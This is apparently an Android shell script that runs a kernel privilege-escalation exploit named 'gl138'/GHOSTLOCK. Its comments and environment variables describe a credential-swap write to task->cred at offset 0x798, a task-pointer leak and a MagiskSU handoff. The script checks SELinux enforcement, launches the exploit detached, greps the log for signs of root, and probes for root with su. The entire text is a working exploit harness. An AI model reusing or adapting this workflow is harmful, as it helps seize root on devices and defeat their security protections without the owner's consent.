#!/system/bin/sh
# AFU decisive run: quiet recipe (proven 12:05: both walks landed, alloc=34/s)
# + gl138 (leak gate + swapcred8) + MagiskSU handoff.
# One variable vs the 12:05 success: W2 aims the role-swapped store at
# task->cred (0x798), which is the slot getuid() actually reads.
svc wifi disable >/dev/null 2>&1
svc bluetooth disable >/dev/null 2>&1
am kill-all >/dev/null 2>&1
sleep 3
cd /data/local/tmp || exit 1
rm -f afu_final_*.log
echo "=== T0 $(date +%H:%M:%S) ==="
echo "enforce=$(cat /sys/fs/selinux/enforce) checkreqprot=$(cat /sys/fs/selinux/checkreqprot)"
echo "unlabeled=$(ls -Z . 2>/dev/null | grep -c unlabeled)"
echo "memfree=$(grep MemFree /proc/meminfo | awk '{print $2}')kB"

GHOSTLOCK_SETTLE=1 \
GHOSTLOCK_CE=unlocked \
GHOSTLOCK_HANDOFF=magisk \
GHOSTLOCK_W2_TARGET=swapcred8 \
GHOSTLOCK_TASK_LEAK=1 \
GHOSTLOCK_MAX_ATTEMPTS=2 \
GHOSTLOCK_W2_SECOND=realcred \
GHOSTLOCK_FLUSH=1 \
setsid nohup ./gl138 >>afu_final_$$.log 2>&1 </dev/null &
echo "launched, waiting for settle + run..."
sleep 110
echo "=== T1 $(date +%H:%M:%S) ==="
L=$(ls -t afu_final_*.log | head -1)
echo "L=$L"
grep -aE "settle|firing|child_pid=|refusing|swapcred8|child uid|child is root|payload creds|doors open|shell up|handoff|magisk|exploit complete|left permissive|enforcing restored|second write|route won" "$L" | tail -20
echo "--- live state ---"
echo "enforce=$(cat /sys/fs/selinux/enforce)"
echo "magiskd=$(ps -A -o NAME 2>/dev/null | grep -c magiskd)"
echo "rootprobe=[$(timeout 5 ./su -c id </dev/null 2>/dev/null | tail -1)]"
echo "--- ksu/magisk log ---"
tail -8 .ghostlock_ksu.log 2>/dev/null
